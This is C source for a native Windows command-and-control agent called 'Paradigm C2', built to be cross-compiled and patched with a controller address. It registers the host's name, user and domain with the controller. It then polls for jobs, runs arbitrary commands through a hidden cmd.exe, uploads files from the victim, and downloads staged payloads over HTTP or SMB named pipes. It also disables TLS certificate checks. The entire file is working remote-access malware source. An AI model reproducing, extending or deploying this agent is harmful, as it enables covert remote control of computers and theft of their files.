/**
 * Paradigm C2 — Native Shellcode Agent
 *
 * Implements the full agent protocol (register, checkin, inwards, outwards)
 * with pluggable transport: HTTP (WinHTTP) or SMB (named pipes).
 *
 * Cross-compile:
 *   x86_64-w64-mingw32-gcc -O2 -s -o agent_x64.exe agent.c -lwinhttp
 *   i686-w64-mingw32-gcc   -O2 -s -o agent_x86.exe agent.c -lwinhttp
 */

#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#pragma comment(lib, "winhttp")

/* ═══════════════════════════════════════════════════════════════════
   CONFIG — patched at generation time by Python
   ═══════════════════════════════════════════════════════════════════ */

#define TRANSPORT_HTTP 0
#define TRANSPORT_SMB  1

#pragma pack(push, 1)
typedef struct {
    char     marker[16];   /* "PARADIGM_CFG_V1\0" */
    unsigned int transport; /* 0=HTTP, 1=SMB */
    unsigned int sleep_ms;  /* milliseconds */
    char     url[512];      /* HTTP: "http://IP:PORT" | SMB: "\\\\host\\pipe\\name" */
} paradigm_config_t;
#pragma pack(pop)

static paradigm_config_t g_config = {
    "PARADIGM_CFG_V1",
    0,
    2000,
    "http://255.255.255.255:65535"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
};

static char g_agent_id[64]   = {0};
static char g_hostname[256]  = {0};
static char g_username[256]  = {0};
static char g_domain[256]    = {0};
static DWORD g_pid           = 0;
static DWORD g_sleep_ms      = 2000;

/* ═══════════════════════════════════════════════════════════════════
   BUFFERS
   ═══════════════════════════════════════════════════════════════════ */

#define BODY_SIZE  (1024 * 64)
#define RESP_SIZE  (1024 * 256)

static char g_body[BODY_SIZE];
static char g_resp[RESP_SIZE];

/* ═══════════════════════════════════════════════════════════════════
   MINIMAL JSON HELPERS
   ═══════════════════════════════════════════════════════════════════ */

/* Extract a string value for "key" from flat JSON object.
   Returns 1 on success, 0 if not found. */
static int json_get_str(const char *json, const char *key, char *out, int outlen) {
    char pattern[128];
    snprintf(pattern, sizeof(pattern), "\"%s\"", key);
    const char *p = strstr(json, pattern);
    if (!p) return 0;
    p += strlen(pattern);
    while (*p == ' ' || *p == ':' || *p == ' ') p++;
    if (*p != '"') return 0;
    p++;
    int i = 0;
    while (*p && *p != '"' && i < outlen - 1) {
        if (*p == '\\' && *(p+1)) { p++; }
        out[i++] = *p++;
    }
    out[i] = '\0';
    return 1;
}

/* Extract an integer value. Returns -1 if not found. */
static int json_get_int(const char *json, const char *key) {
    char pattern[128];
    snprintf(pattern, sizeof(pattern), "\"%s\"", key);
    const char *p = strstr(json, pattern);
    if (!p) return -1;
    p += strlen(pattern);
    while (*p == ' ' || *p == ':') p++;
    return atoi(p);
}

/* Escape a string for JSON embedding. */
static void json_escape(const char *in, char *out, int outlen) {
    int j = 0;
    for (int i = 0; in[i] && j < outlen - 2; i++) {
        char c = in[i];
        if (c == '"' || c == '\\') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\';
            out[j++] = c;
        } else if (c == '\n') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\';
            out[j++] = 'n';
        } else if (c == '\r') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\';
            out[j++] = 'r';
        } else if (c == '\t') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\';
            out[j++] = 't';
        } else if ((unsigned char)c < 0x20) {
            /* skip other control chars */
        } else {
            out[j++] = c;
        }
    }
    out[j] = '\0';
}

/* ═══════════════════════════════════════════════════════════════════
   BASE64 ENCODER (for file uploads)
   ═══════════════════════════════════════════════════════════════════ */

static const char b64_table[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static char *base64_encode(const unsigned char *data, DWORD len, DWORD *out_len) {
    DWORD olen = 4 * ((len + 2) / 3);
    char *out = (char *)malloc(olen + 1);
    if (!out) return NULL;
    DWORD i, j;
    for (i = 0, j = 0; i + 2 < len; i += 3, j += 4) {
        unsigned int v = ((unsigned int)data[i] << 16) |
                         ((unsigned int)data[i+1] << 8) |
                         data[i+2];
        out[j]   = b64_table[(v >> 18) & 0x3F];
        out[j+1] = b64_table[(v >> 12) & 0x3F];
        out[j+2] = b64_table[(v >>  6) & 0x3F];
        out[j+3] = b64_table[v & 0x3F];
    }
    if (i < len) {
        unsigned int v = (unsigned int)data[i] << 16;
        if (i + 1 < len) v |= (unsigned int)data[i+1] << 8;
        out[j]   = b64_table[(v >> 18) & 0x3F];
        out[j+1] = b64_table[(v >> 12) & 0x3F];
        out[j+2] = (i + 1 < len) ? b64_table[(v >> 6) & 0x3F] : '=';
        out[j+3] = '=';
        j += 4;
    }
    out[j] = '\0';
    if (out_len) *out_len = j;
    return out;
}

/* ═══════════════════════════════════════════════════════════════════
   HTTP TRANSPORT (WinHTTP)
   ═══════════════════════════════════════════════════════════════════ */

static HINTERNET g_http_session = NULL;
static HINTERNET g_http_connect = NULL;
static wchar_t   g_http_host[256] = {0};
static int        g_http_port = 0;
static int        g_http_tls  = 0;

static int http_init(void) {
    /* Parse URL: http(s)://host:port */
    char *url = g_config.url;
    g_http_tls = (strncmp(url, "https://", 8) == 0);
    char *host_start = url + (g_http_tls ? 8 : 7);
    char *colon = strrchr(host_start, ':');
    char host_a[256] = {0};

    if (colon) {
        int hlen = (int)(colon - host_start);
        if (hlen > 255) hlen = 255;
        memcpy(host_a, host_start, hlen);
        g_http_port = atoi(colon + 1);
    } else {
        strncpy(host_a, host_start, 255);
        g_http_port = g_http_tls ? 443 : 80;
    }
    /* Remove trailing slash */
    int hl = (int)strlen(host_a);
    if (hl > 0 && host_a[hl-1] == '/') host_a[hl-1] = '\0';

    MultiByteToWideChar(CP_UTF8, 0, host_a, -1, g_http_host, 256);

    g_http_session = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!g_http_session) return 0;

    g_http_connect = WinHttpConnect(g_http_session, g_http_host,
                                     (INTERNET_PORT)g_http_port, 0);
    return g_http_connect != NULL;
}

/* Send HTTP request. Returns response body length, -1 on error. */
static int http_request(const wchar_t *method, const char *path,
                        const char *body, int body_len,
                        char *resp, int resp_size, int *status_code) {
    wchar_t wpath[1024];
    MultiByteToWideChar(CP_UTF8, 0, path, -1, wpath, 1024);

    DWORD flags = g_http_tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hReq = WinHttpOpenRequest(g_http_connect, method, wpath,
                                         NULL, WINHTTP_NO_REFERER,
                                         WINHTTP_DEFAULT_ACCEPT_TYPES,
                                         flags);
    if (!hReq) return -1;

    /* Ignore cert errors for self-signed TLS */
    if (g_http_tls) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                          SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS,
                         &sec_flags, sizeof(sec_flags));
    }

    LPCWSTR hdrs = (body && body_len > 0)
        ? L"Content-Type: application/json"
        : WINHTTP_NO_ADDITIONAL_HEADERS;
    DWORD hdrs_len = (body && body_len > 0) ? (DWORD)-1 : 0;

    BOOL ok = WinHttpSendRequest(hReq, hdrs, hdrs_len,
                                  (LPVOID)body, body_len, body_len, 0);
    if (!ok) { WinHttpCloseHandle(hReq); return -1; }

    ok = WinHttpReceiveResponse(hReq, NULL);
    if (!ok) { WinHttpCloseHandle(hReq); return -1; }

    /* Get status code */
    DWORD sc = 0, sc_size = sizeof(sc);
    WinHttpQueryHeaders(hReq,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &sc, &sc_size,
        WINHTTP_NO_HEADER_INDEX);
    if (status_code) *status_code = (int)sc;

    /* Read response body */
    int total = 0;
    DWORD avail, rd;
    while (WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
        if (total + (int)avail >= resp_size - 1) avail = resp_size - total - 1;
        if (avail == 0) break;
        if (!WinHttpReadData(hReq, resp + total, avail, &rd)) break;
        total += rd;
    }
    resp[total] = '\0';

    WinHttpCloseHandle(hReq);
    return total;
}

static int http_post(const char *path, const char *body, char *resp, int resp_size, int *sc) {
    return http_request(L"POST", path, body, body ? (int)strlen(body) : 0, resp, resp_size, sc);
}

static int http_get(const char *path, char *resp, int resp_size, int *sc) {
    return http_request(L"GET", path, NULL, 0, resp, resp_size, sc);
}

/* ═══════════════════════════════════════════════════════════════════
   SMB TRANSPORT (Named Pipes)
   ═══════════════════════════════════════════════════════════════════ */

static HANDLE g_pipe = INVALID_HANDLE_VALUE;

static int smb_connect(void) {
    if (g_pipe != INVALID_HANDLE_VALUE) {
        CloseHandle(g_pipe);
        g_pipe = INVALID_HANDLE_VALUE;
    }
    /* g_config.url contains "\\\\host\\pipe\\name" */
    g_pipe = CreateFileA(g_config.url,
                         GENERIC_READ | GENERIC_WRITE,
                         0, NULL, OPEN_EXISTING, 0, NULL);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        /* Wait and retry once */
        if (WaitNamedPipeA(g_config.url, 10000)) {
            g_pipe = CreateFileA(g_config.url,
                                 GENERIC_READ | GENERIC_WRITE,
                                 0, NULL, OPEN_EXISTING, 0, NULL);
        }
    }
    if (g_pipe == INVALID_HANDLE_VALUE) return 0;
    DWORD mode = PIPE_READMODE_BYTE;
    SetNamedPipeHandleState(g_pipe, &mode, NULL, NULL);
    return 1;
}

static int smb_write(const char *data, int len) {
    /* 4-byte big-endian length prefix + payload */
    unsigned char lenbuf[4];
    lenbuf[0] = (len >> 24) & 0xFF;
    lenbuf[1] = (len >> 16) & 0xFF;
    lenbuf[2] = (len >>  8) & 0xFF;
    lenbuf[3] = len & 0xFF;
    DWORD written;
    if (!WriteFile(g_pipe, lenbuf, 4, &written, NULL) || written != 4) return 0;
    if (!WriteFile(g_pipe, data, len, &written, NULL) || (int)written != len) return 0;
    FlushFileBuffers(g_pipe);
    return 1;
}

static int smb_read(char *buf, int bufsize) {
    unsigned char lenbuf[4];
    DWORD rd;
    DWORD total_read = 0;
    /* Read exactly 4 bytes for length */
    while (total_read < 4) {
        if (!ReadFile(g_pipe, lenbuf + total_read, 4 - total_read, &rd, NULL) || rd == 0)
            return -1;
        total_read += rd;
    }
    int len = ((int)lenbuf[0] << 24) | ((int)lenbuf[1] << 16) |
              ((int)lenbuf[2] << 8)  | (int)lenbuf[3];
    if (len <= 0 || len >= bufsize) return -1;
    int got = 0;
    while (got < len) {
        if (!ReadFile(g_pipe, buf + got, len - got, &rd, NULL) || rd == 0)
            return -1;
        got += rd;
    }
    buf[len] = '\0';
    return len;
}

/* Send JSON, receive JSON response. Returns response length or -1. */
static int smb_send_recv(const char *json, char *resp, int resp_size) {
    if (!smb_write(json, (int)strlen(json))) return -1;
    return smb_read(resp, resp_size);
}

/* ═══════════════════════════════════════════════════════════════════
   TRANSPORT DISPATCH
   ═══════════════════════════════════════════════════════════════════ */

static int transport_init(void) {
    if (g_config.transport == TRANSPORT_HTTP) return http_init();
    if (g_config.transport == TRANSPORT_SMB)  return smb_connect();
    return 0;
}

/* POST JSON, get JSON response. Returns response length or -1. */
static int transport_post(const char *path, const char *json,
                           char *resp, int resp_size, int *status_code) {
    if (g_config.transport == TRANSPORT_HTTP) {
        return http_post(path, json, resp, resp_size, status_code);
    }
    /* SMB: wrap path as "action" field. For SMB, path like "/register" → action "register" */
    /* Build SMB envelope: merge action into the JSON body */
    char action[64] = {0};
    const char *a = path;
    if (*a == '/') a++;
    /* extract first path component */
    int i = 0;
    while (a[i] && a[i] != '/' && a[i] != '?' && i < 63) {
        action[i] = a[i]; i++;
    }
    action[i] = '\0';

    /* Inject "action":"xxx" into JSON object */
    char smb_body[BODY_SIZE];
    if (json && json[0] == '{') {
        snprintf(smb_body, sizeof(smb_body), "{\"action\":\"%s\",%s",
                 action, json + 1);
    } else {
        snprintf(smb_body, sizeof(smb_body), "{\"action\":\"%s\"}", action);
    }
    int r = smb_send_recv(smb_body, resp, resp_size);
    if (status_code) *status_code = (r > 0) ? 200 : 0;
    return r;
}

/* GET path, get response. Returns length or -1. */
static int transport_get(const char *path, char *resp, int resp_size, int *status_code) {
    if (g_config.transport == TRANSPORT_HTTP) {
        return http_get(path, resp, resp_size, status_code);
    }
    /* SMB: send action request */
    /* Parse path: /inwards?id=xxx → action=inwards, id=xxx */
    char action[64] = {0};
    const char *a = path;
    if (*a == '/') a++;
    int i = 0;
    while (a[i] && a[i] != '/' && a[i] != '?' && i < 63) {
        action[i] = a[i]; i++;
    }
    action[i] = '\0';

    char smb_body[BODY_SIZE];
    const char *qmark = strchr(path, '?');
    if (qmark && strstr(qmark, "id=")) {
        const char *idval = strstr(qmark, "id=") + 3;
        char idstr[64] = {0};
        int j = 0;
        while (idval[j] && idval[j] != '&' && j < 63) {
            idstr[j] = idval[j]; j++;
        }
        idstr[j] = '\0';
        snprintf(smb_body, sizeof(smb_body),
                 "{\"action\":\"%s\",\"id\":\"%s\"}", action, idstr);
    } else {
        snprintf(smb_body, sizeof(smb_body), "{\"action\":\"%s\"}", action);
    }
    int r = smb_send_recv(smb_body, resp, resp_size);
    if (status_code) {
        /* SMB: check for "no_work" status → simulate 204 */
        if (r > 0 && strstr(resp, "\"no_work\"")) {
            *status_code = 204;
        } else {
            *status_code = (r > 0) ? 200 : 0;
        }
    }
    return r;
}

/* ═══════════════════════════════════════════════════════════════════
   COMMAND EXECUTION
   ═══════════════════════════════════════════════════════════════════ */

static int exec_cmd(const char *cmd, char *output, int outsize) {
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return 0;
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    ZeroMemory(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;
    si.hStdInput  = NULL;

    char cmdline[4096];
    snprintf(cmdline, sizeof(cmdline), "cmd.exe /c %s", cmd);

    BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                              CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    CloseHandle(hWrite);

    if (!ok) {
        CloseHandle(hRead);
        snprintf(output, outsize, "CreateProcess failed: %lu", GetLastError());
        return 0;
    }

    /* Read output */
    int total = 0;
    DWORD rd;
    while (total < outsize - 1) {
        if (!ReadFile(hRead, output + total, outsize - total - 1, &rd, NULL) || rd == 0)
            break;
        total += rd;
    }
    output[total] = '\0';
    CloseHandle(hRead);

    WaitForSingleObject(pi.hProcess, 30000);
    DWORD exitCode = 0;
    GetExitCodeProcess(pi.hProcess, &exitCode);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (exitCode == 0) ? 1 : 0;
}

/* ═══════════════════════════════════════════════════════════════════
   AGENT PROTOCOL
   ═══════════════════════════════════════════════════════════════════ */

static void gather_info(void) {
    DWORD sz;
    sz = sizeof(g_hostname);
    GetComputerNameA(g_hostname, &sz);
    sz = sizeof(g_username);
    GetUserNameA(g_username, &sz);

    /* Domain from environment */
    GetEnvironmentVariableA("USERDOMAIN", g_domain, sizeof(g_domain));

    g_pid = GetCurrentProcessId();
    g_sleep_ms = g_config.sleep_ms;
}

static int agent_register(void) {
    const char *arch = (sizeof(void*) == 8) ? "x64" : "x86";
    char esc_hostname[512], esc_username[512], esc_domain[512];
    json_escape(g_hostname, esc_hostname, sizeof(esc_hostname));
    json_escape(g_username, esc_username, sizeof(esc_username));
    json_escape(g_domain, esc_domain, sizeof(esc_domain));
    snprintf(g_body, sizeof(g_body),
        "{\"hostname\":\"%s\",\"username\":\"%s\",\"domain\":\"%s\","
        "\"pid\":%lu,\"arch\":\"%s\",\"os\":\"windows\","
        "\"proc\":\"native\",\"sleep\":%d}",
        esc_hostname, esc_username, esc_domain,
        (unsigned long)g_pid, arch,
        (int)(g_sleep_ms / 1000));

    int sc = 0;
    int r = transport_post("/register", g_body, g_resp, RESP_SIZE, &sc);
    if (r <= 0) return 0;

    return json_get_str(g_resp, "id", g_agent_id, sizeof(g_agent_id));
}

static void agent_checkin(void) {
    char cwd[MAX_PATH] = {0};
    char cwd_esc[MAX_PATH * 2] = {0};
    GetCurrentDirectoryA(MAX_PATH, cwd);
    json_escape(cwd, cwd_esc, sizeof(cwd_esc));
    const char *arch = (sizeof(void*) == 8) ? "x64" : "x86";
    char esc_hostname[512], esc_username[512], esc_domain[512];
    json_escape(g_hostname, esc_hostname, sizeof(esc_hostname));
    json_escape(g_username, esc_username, sizeof(esc_username));
    json_escape(g_domain, esc_domain, sizeof(esc_domain));

    snprintf(g_body, sizeof(g_body),
        "{\"id\":\"%s\",\"hostname\":\"%s\",\"username\":\"%s\","
        "\"domain\":\"%s\",\"pid\":%lu,\"cwd\":\"%s\","
        "\"arch\":\"%s\",\"os\":\"windows\",\"proc\":\"native\","
        "\"sleep\":%d}",
        g_agent_id, esc_hostname, esc_username, esc_domain,
        (unsigned long)g_pid, cwd_esc, arch,
        (int)(g_sleep_ms / 1000));

    int sc = 0;
    transport_post("/checkin", g_body, g_resp, RESP_SIZE, &sc);

    /* Handle re-register */
    if (strstr(g_resp, "re-register")) {
        g_agent_id[0] = '\0';
    }
}

static void agent_post_result(const char *jid, int ok, const char *result) {
    char cwd[MAX_PATH] = {0};
    char cwd_esc[MAX_PATH * 2] = {0};
    GetCurrentDirectoryA(MAX_PATH, cwd);
    json_escape(cwd, cwd_esc, sizeof(cwd_esc));

    /* Escape result for JSON */
    static char escaped[RESP_SIZE];
    json_escape(result, escaped, sizeof(escaped));

    int needed = (int)strlen(escaped) + 512;
    char *body = (char *)VirtualAlloc(NULL, needed, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!body) return;
    snprintf(body, needed,
        "{\"id\":\"%s\",\"ok\":%s,\"result\":\"%s\",\"cwd\":\"%s\"}",
        jid, ok ? "true" : "false", escaped, cwd_esc);

    int sc = 0;
    transport_post("/outwards", body, g_resp, RESP_SIZE, &sc);
    VirtualFree(body, 0, MEM_RELEASE);
}

static void handle_upload(const char *path, const char *jid) {
    /* Read file, base64 encode, POST to /upload */
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                             NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        agent_post_result(jid, 0, "Failed to open file");
        return;
    }
    DWORD filesize = GetFileSize(hf, NULL);
    if (filesize == INVALID_FILE_SIZE || filesize > 50 * 1024 * 1024) {
        CloseHandle(hf);
        agent_post_result(jid, 0, "File too large or unreadable");
        return;
    }
    unsigned char *fbuf = (unsigned char *)malloc(filesize);
    if (!fbuf) { CloseHandle(hf); agent_post_result(jid, 0, "malloc failed"); return; }
    DWORD rd;
    ReadFile(hf, fbuf, filesize, &rd, NULL);
    CloseHandle(hf);

    DWORD b64len;
    char *b64 = base64_encode(fbuf, rd, &b64len);
    free(fbuf);
    if (!b64) { agent_post_result(jid, 0, "base64 encode failed"); return; }

    /* Extract basename */
    const char *basename = strrchr(path, '\\');
    if (!basename) basename = strrchr(path, '/');
    basename = basename ? basename + 1 : path;

    /* Build upload body — may be very large, allocate dynamically */
    int bodylen = (int)b64len + 256;
    char *ubody = (char *)malloc(bodylen);
    if (!ubody) { free(b64); agent_post_result(jid, 0, "malloc failed"); return; }
    snprintf(ubody, bodylen, "{\"filename\":\"%s\",\"content\":\"%s\"}", basename, b64);
    free(b64);

    int sc = 0;
    transport_post("/upload", ubody, g_resp, RESP_SIZE, &sc);
    free(ubody);

    char msg[512];
    snprintf(msg, sizeof(msg), "Uploaded: %s (%lu bytes)", path, (unsigned long)rd);
    agent_post_result(jid, 1, msg);
}

static void handle_fetch(const char *stage_id, const char *dest, const char *jid) {
    char path[512];
    snprintf(path, sizeof(path), "/staged/%s", stage_id);

    int sc = 0;
    /* For HTTP, GET the staged file */
    if (g_config.transport == TRANSPORT_HTTP) {
        /* We need binary data, but our resp buffer is char. This works for
           files up to RESP_SIZE. For larger files, we'd need streaming. */
        int r = http_get(path, g_resp, RESP_SIZE, &sc);
        if (r <= 0 || sc != 200) {
            agent_post_result(jid, 0, "Failed to fetch staged file");
            return;
        }
        HANDLE hf = CreateFileA(dest, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        if (hf == INVALID_HANDLE_VALUE) {
            agent_post_result(jid, 0, "Failed to create output file");
            return;
        }
        DWORD written;
        WriteFile(hf, g_resp, r, &written, NULL);
        CloseHandle(hf);
    } else {
        /* SMB: not directly applicable, but we can try via the pipe protocol */
        agent_post_result(jid, 0, "Fetch not supported over SMB transport");
        return;
    }

    char msg[512];
    snprintf(msg, sizeof(msg), "Saved: %s", dest);
    agent_post_result(jid, 1, msg);
}

/* ═══════════════════════════════════════════════════════════════════
   MAIN LOOP
   ═══════════════════════════════════════════════════════════════════ */

int main(void) {
    gather_info();

    if (!transport_init()) {
        return 1;
    }

    /* Register with retry */
    int fail_count = 0;
    int max_fails = 5;

    while (!g_agent_id[0]) {
        if (agent_register()) break;
        fail_count++;
        if (fail_count >= max_fails) return 1;
        Sleep(g_sleep_ms);
        /* Reconnect on failure */
        if (g_config.transport == TRANSPORT_SMB) smb_connect();
        if (g_config.transport == TRANSPORT_HTTP) {
            if (g_http_connect) { WinHttpCloseHandle(g_http_connect); g_http_connect = NULL; }
            if (g_http_session) { WinHttpCloseHandle(g_http_session); g_http_session = NULL; }
            http_init();
        }
    }

    /* Main poll loop */
    fail_count = 0;
    while (1) {
        /* Checkin */
        agent_checkin();

        /* Re-register if needed */
        if (!g_agent_id[0]) {
            while (!g_agent_id[0]) {
                if (agent_register()) break;
                Sleep(g_sleep_ms);
                if (g_config.transport == TRANSPORT_SMB) smb_connect();
                if (g_config.transport == TRANSPORT_HTTP) {
                    if (g_http_connect) { WinHttpCloseHandle(g_http_connect); g_http_connect = NULL; }
                    if (g_http_session) { WinHttpCloseHandle(g_http_session); g_http_session = NULL; }
                    http_init();
                }
            }
            continue;
        }

        /* Poll for work */
        char poll_path[256];
        snprintf(poll_path, sizeof(poll_path), "/inwards?id=%s", g_agent_id);
        int sc = 0;
        int r = transport_get(poll_path, g_resp, RESP_SIZE, &sc);

        if (r <= 0 || sc == 204) {
            fail_count = (r < 0) ? fail_count + 1 : 0;
            if (fail_count >= max_fails) break;
            Sleep(g_sleep_ms);
            if (r < 0 && g_config.transport == TRANSPORT_SMB) smb_connect();
            if (r < 0 && g_config.transport == TRANSPORT_HTTP) {
                if (g_http_connect) { WinHttpCloseHandle(g_http_connect); g_http_connect = NULL; }
                if (g_http_session) { WinHttpCloseHandle(g_http_session); g_http_session = NULL; }
                http_init();
            }
            continue;
        }
        fail_count = 0;

        /* Check for re-register action */
        char action[64] = {0};
        json_get_str(g_resp, "action", action, sizeof(action));
        if (strcmp(action, "re-register") == 0) {
            g_agent_id[0] = '\0';
            Sleep(g_sleep_ms);
            continue;
        }

        /* Parse job */
        char jid[64] = {0};
        char op[4096] = {0};
        json_get_str(g_resp, "id", jid, sizeof(jid));
        json_get_str(g_resp, "op", op, sizeof(op));

        if (!jid[0] || !op[0]) {
            Sleep(g_sleep_ms);
            continue;
        }

        /* --- Built-in ops --- */

        /* __sleep__ N */
        if (strncmp(op, "__sleep__ ", 10) == 0) {
            int secs = atoi(op + 10);
            if (secs > 0) {
                g_sleep_ms = (DWORD)(secs * 1000);
                char msg[128];
                snprintf(msg, sizeof(msg), "Sleep set to %d seconds", secs);
                agent_post_result(jid, 1, msg);
            } else {
                agent_post_result(jid, 0, "Invalid sleep value");
            }
            continue;
        }

        /* __kill__ */
        if (strcmp(op, "__kill__") == 0) {
            agent_post_result(jid, 1, "Agent terminated");
            if (g_config.transport == TRANSPORT_SMB && g_pipe != INVALID_HANDLE_VALUE)
                CloseHandle(g_pipe);
            ExitProcess(0);
        }

        /* __upload__ <path> */
        if (strncmp(op, "__upload__ ", 11) == 0) {
            char filepath[MAX_PATH];
            strncpy(filepath, op + 11, MAX_PATH - 1);
            filepath[MAX_PATH - 1] = '\0';
            /* Trim quotes */
            int flen = (int)strlen(filepath);
            if (flen > 1 && (filepath[0] == '\'' || filepath[0] == '"')) {
                memmove(filepath, filepath + 1, flen);
                flen = (int)strlen(filepath);
                if (flen > 0 && (filepath[flen-1] == '\'' || filepath[flen-1] == '"'))
                    filepath[flen-1] = '\0';
            }
            handle_upload(filepath, jid);
            continue;
        }

        /* __fetch__ <stage_id> <dest_path> */
        if (strncmp(op, "__fetch__ ", 10) == 0) {
            char sid[64] = {0}, dest[MAX_PATH] = {0};
            const char *p = op + 10;
            int i = 0;
            while (*p && *p != ' ' && i < 63) sid[i++] = *p++;
            sid[i] = '\0';
            while (*p == ' ') p++;
            strncpy(dest, p, MAX_PATH - 1);
            /* Trim quotes */
            int dlen = (int)strlen(dest);
            if (dlen > 1 && (dest[0] == '\'' || dest[0] == '"')) {
                memmove(dest, dest + 1, dlen);
                dlen = (int)strlen(dest);
                if (dlen > 0 && (dest[dlen-1] == '\'' || dest[dlen-1] == '"'))
                    dest[dlen-1] = '\0';
            }
            handle_fetch(sid, dest, jid);
            continue;
        }

        /* __cd__ <path> */
        if (strncmp(op, "__cd__ ", 7) == 0) {
            char target[MAX_PATH];
            strncpy(target, op + 7, MAX_PATH - 1);
            target[MAX_PATH - 1] = '\0';
            /* Trim quotes */
            int tlen = (int)strlen(target);
            if (tlen > 1 && (target[0] == '\'' || target[0] == '"')) {
                memmove(target, target + 1, tlen);
                tlen = (int)strlen(target);
                if (tlen > 0 && (target[tlen-1] == '\'' || target[tlen-1] == '"'))
                    target[tlen-1] = '\0';
            }
            if (SetCurrentDirectoryA(target)) {
                char cwd[MAX_PATH];
                GetCurrentDirectoryA(MAX_PATH, cwd);
                agent_post_result(jid, 1, cwd);
            } else {
                agent_post_result(jid, 0, "Failed to change directory");
            }
            continue;
        }

        /* --- Default: execute command --- */
        static char cmd_output[RESP_SIZE];
        int ok = exec_cmd(op, cmd_output, sizeof(cmd_output));
        agent_post_result(jid, ok, cmd_output);

        Sleep(100); /* Small delay between jobs */
    }

    return 0;
}
